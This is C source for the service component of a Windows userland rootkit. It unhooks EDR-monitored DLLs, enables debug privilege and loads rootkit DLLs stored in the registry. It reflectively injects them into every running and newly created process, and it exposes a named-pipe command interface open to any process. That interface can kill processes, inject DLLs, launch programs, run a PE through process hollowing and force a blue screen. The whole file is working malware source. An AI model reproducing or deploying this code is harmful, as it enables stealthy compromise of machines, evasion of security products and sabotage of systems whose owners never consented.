#include "Service.h"
#include "Unhook.h"
#include "ctdef.h"
#include "ctbuild.h"
#include "ctwin.h"
#include "ctconfig.h"
#include "ctprocess.h"
#include "ctheader.h"
#include "ProcessListener.h"
#include "ControlPipeListener.h"
#include <Shlwapi.h>
#include <Psapi.h>

BOOL WINAPI DllMain(_In_ HINSTANCE module, _In_ DWORD reason, _In_ LPVOID reserved)
{
	if (reason == DLL_PROCESS_ATTACH)
	{
		if (!InitializeService())
		{
			// If the ct service could not initialize, it is either already attached, or failed to initialize, detach the DLL.
			return FALSE;
		}
	}
	else if (reason == DLL_PROCESS_DETACH)
	{
		UninitializeService();
	}

	return TRUE;
}

BOOL InitializeService()
{
	// Unhook DLL's that are monitored by EDR.
	Unhook();

	// If the service is already running (e.g. Install.exe was run twice), gracefully terminate it, and continue initialization.
	LPVOID existingServiceDetachAddress;
	if (GetCTHeader(&existingServiceDetachAddress) == CT_SERVICE_SIGNATURE)
	{
		// The DetachService() function pointer to the already running ct service is called.
		// After this function returns, the previous ct service is completely unloaded.

		((VOID(*)())existingServiceDetachAddress)();
	}

	// Write the ct header.
	// The service is not a feature payload: it installs no hook mask, only its build identity,
	// so a stale in-memory service copy can still be recognised.
	if (!WriteCTHeader(CT_SERVICE_SIGNATURE, DetachService, (WORD)CT_BUILD_NUMBER, 0)) return FALSE;

	EnabledDebugPrivilege();

	// Get both ct DLL's.
	HKEY key;
	if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE", 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS ||
		RegQueryValueExW(key, HIDE_PREFIX L"dll32", NULL, NULL, NULL, &RootkitDll32Size) != ERROR_SUCCESS ||
		RegQueryValueExW(key, HIDE_PREFIX L"dll64", NULL, NULL, NULL, &RootkitDll64Size) != ERROR_SUCCESS) return FALSE;

	RootkitDll32 = NEW_ARRAY(BYTE, RootkitDll32Size);
	RootkitDll64 = NEW_ARRAY(BYTE, RootkitDll64Size);

	if (RegQueryValueExW(key, HIDE_PREFIX L"dll32", NULL, NULL, RootkitDll32, &RootkitDll32Size) != ERROR_SUCCESS ||
		RegQueryValueExW(key, HIDE_PREFIX L"dll64", NULL, NULL, RootkitDll64, &RootkitDll64Size) != ERROR_SUCCESS) return FALSE;

	RegCloseKey(key);

	// Create HKEY_LOCAL_MACHINE\SOFTWARE\$7c and set DACL to allow full access by any user.
	InstallCTConfig();

	// When the NtResumeThread hook is called, the ct service is notified through a named pipe connection.
	// This will trigger the following callback and the child process is injected.
	// After it's injected, NtResumeThread is executed in the parent process.
	// This way, ct is injected before the first instruction is run in the child process.
	ChildProcessListenerThread = ChildProcessListener(ChildProcessCallback);

	// In addition, check for new processes every 100 ms that might have been missed by child process hooking.
	// This is particularly the case for child processes of protected processes (such as services.exe), because protected processes cannot be injected.
	// In the first iteration, the callback is invoked for every currently running process, making this the initial injection into all processes.
	NewProcessListenerThread = NewProcessListener(NewProcessCallback);

	// Open a named pipe to receive commands from any process.
	ControlPipeListenerThread = ControlPipeListener(ControlCallback);

	// There are no implications when injecting a process twice.
	// If the CT_SIGNATURE is already present in the target process, the newly injected DLL will just unload itself.

	// Perform startup of custom files.
	PCT_CONFIG config = LoadCTConfig();

	for (DWORD i = 0; i < config->StartupFiles->Count; i++)
	{
		ShellExecuteW(NULL, L"open", config->StartupFiles->Values[i], NULL, NULL, SW_SHOW);
	}

	DeleteCTConfig(config);

	return TRUE;
}
VOID UninitializeService()
{
	if (ChildProcessListenerThread)
	{
		TerminateThread(ChildProcessListenerThread, 0);
		CloseHandle(ChildProcessListenerThread);
		ChildProcessListenerThread = NULL;
	}

	if (NewProcessListenerThread)
	{
		TerminateThread(NewProcessListenerThread, 0);
		CloseHandle(NewProcessListenerThread);
		NewProcessListenerThread = NULL;
	}

	RemoveCTHeader();

	if (ControlPipeListenerThread)
	{
		// Terminating the control pipe thread must be the last action!
		// If this funcion was called from ControlCallback, the current thread will terminate,
		// thus, this function will cease to execute.

		TerminateThread(ControlPipeListenerThread, 0);
		CloseHandle(ControlPipeListenerThread);
		ControlPipeListenerThread = NULL;
	}
}
static VOID DetachService()
{
	// A thread was created with a pointer to DetachService(), thus requesting the ct service to remove itself gracefully.
	UninitializeService();
}

VOID ChildProcessCallback(DWORD processId)
{
	// Hook the newly created child processes before it is actually started.
	// After this function returns, the original NtResumeThread is called.

	if (!IsInjectionPaused)
	{
		InjectDllReflective(processId, RootkitDll32, RootkitDll32Size, 100);
		InjectDllReflective(processId, RootkitDll64, RootkitDll64Size, 100);
	}
}
VOID NewProcessCallback(DWORD processId)
{
	// Hook new processes that might have been missed by child process hooking.

	if (!IsInjectionPaused)
	{
		InjectDllReflective(processId, RootkitDll32, RootkitDll32Size, 0);
		InjectDllReflective(processId, RootkitDll64, RootkitDll64Size, 0);
	}
}
VOID ControlCallback(DWORD controlCode, HANDLE pipe)
{
	// The ct service received a command from another process.

	switch (controlCode)
	{
		case CONTROL_CT_TERMINATE_SERVICE:
		{
			UninitializeService();
			break;
		}
		case CONTROL_CT_UNINSTALL:
		{
			HKEY key;
			if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE", 0, KEY_ALL_ACCESS, &key) == ERROR_SUCCESS)
			{
				RegDeleteValueW(key, HIDE_PREFIX L"stager");
				RegDeleteValueW(key, HIDE_PREFIX L"dll32");
				RegDeleteValueW(key, HIDE_PREFIX L"dll64");
			}

			DeleteWindowsService(CT_SERVICE_NAME);
			DetachAllInjectedProcesses();
			UninstallCTConfig();
			UninitializeService();
			break;
		}
		case CONTROL_CT_PAUSE_INJECTION:
		{
			IsInjectionPaused = TRUE;
			break;
		}
		case CONTROL_CT_RESUME_INJECTION:
		{
			IsInjectionPaused = FALSE;
			break;
		}
		case CONTROL_PROCESSES_INJECT:
		{
			DWORD processId;
			DWORD bytesRead;
			if (ReadFile(pipe, &processId, sizeof(DWORD), &bytesRead, NULL) && bytesRead == sizeof(DWORD))
			{
				InjectDllReflective(processId, RootkitDll32, RootkitDll32Size, 0);
				InjectDllReflective(processId, RootkitDll64, RootkitDll64Size, 0);
			}

			break;
		}
		case CONTROL_PROCESSES_INJECT_ALL:
		{
			InjectAllProcesses(RootkitDll32, RootkitDll32Size, RootkitDll64, RootkitDll64Size);
			break;
		}
		case CONTROL_PROCESSES_DETACH:
		{
			DWORD processId;
			DWORD bytesRead;
			if (ReadFile(pipe, &processId, sizeof(DWORD), &bytesRead, NULL) && bytesRead == sizeof(DWORD))
			{
				DetachInjectedProcessById(processId);
			}

			break;
		}
		case CONTROL_PROCESSES_DETACH_ALL:
		{
			DetachAllInjectedProcesses();
			break;
		}
		case CONTROL_PROCESSES_TERMINATE_ID:
		{
			DWORD processId;
			DWORD bytesRead;
			if (ReadFile(pipe, &processId, sizeof(DWORD), &bytesRead, NULL) && bytesRead == sizeof(DWORD))
			{
				HANDLE process = OpenProcess(PROCESS_TERMINATE, FALSE, processId);
				if (process)
				{
					TerminateProcess(process, 0);
					CloseHandle(process);
				}
			}

			break;
		}
		case CONTROL_PROCESSES_TERMINATE_NAME:
		{
			WCHAR name[MAX_PATH + 1];
			if (ReadFileStringW(pipe, name, MAX_PATH + 1))
			{
				LPDWORD processes = NEW_ARRAY(DWORD, 10000);
				DWORD processCount = 0;
				WCHAR processName[MAX_PATH + 1];

				if (EnumProcesses(processes, 10000 * sizeof(DWORD), &processCount))
				{
					processCount /= sizeof(DWORD);

					for (DWORD i = 0; i < processCount; i++)
					{
						if (GetProcessFileName(processes[i], processName, MAX_PATH) && !StrCmpIW(processName, name))
						{
							HANDLE process = OpenProcess(PROCESS_TERMINATE, FALSE, processes[i]);
							if (process)
							{
								TerminateProcess(process, 0);
								CloseHandle(process);
							}
						}
					}
				}

				FREE(processes);
			}
			break;
		}
		case CONTROL_PROCESSES_LOAD_LIBRARY:
		{
			DWORD processId;
			DWORD bytesRead;
			if (ReadFile(pipe, &processId, sizeof(DWORD), &bytesRead, NULL) && bytesRead == sizeof(DWORD))
			{
				WCHAR dllPath[MAX_PATH + 1];
				if (ReadFileStringW(pipe, dllPath, MAX_PATH + 1))
				{
					InjectDll(processId, dllPath);
				}
			}

			break;
		}
		case CONTROL_USER_SHELLEXEC:
		{
			WCHAR file[MAX_PATH + 1];
			WCHAR commandLine[MAX_PATH + 1];

			if (ReadFileStringW(pipe, file, MAX_PATH + 1) &&
				ReadFileStringW(pipe, commandLine, MAX_PATH + 1))
			{
				ShellExecuteW(NULL, L"open", file, commandLine, NULL, SW_SHOW);
			}
			break;
		}
		case CONTROL_USER_RUNPE:
		{
			WCHAR path[MAX_PATH + 1];
			if (ReadFileStringW(pipe, path, MAX_PATH + 1))
			{
				DWORD fileSize;
				DWORD bytesRead;
				if (ReadFile(pipe, &fileSize, sizeof(DWORD), &bytesRead, NULL) && bytesRead == sizeof(DWORD))
				{
					LPBYTE file = NEW_ARRAY(BYTE, fileSize);
					if (ReadFile(pipe, file, fileSize, &bytesRead, NULL) && bytesRead == fileSize)
					{
						RunPE(path, file);
					}
					FREE(file);
				}
			}

			break;
		}
		case CONTROL_SYSTEM_BSOD:
		{
			BOOLEAN previousValue = FALSE;
			CT_RtlAdjustPrivilege(20, TRUE, FALSE, &previousValue);

			BOOLEAN oldIsCritical = FALSE;
			CT_RtlSetProcessIsCritical(TRUE, &oldIsCritical, FALSE);

			ExitProcess(0);
			break;
		}
	}
}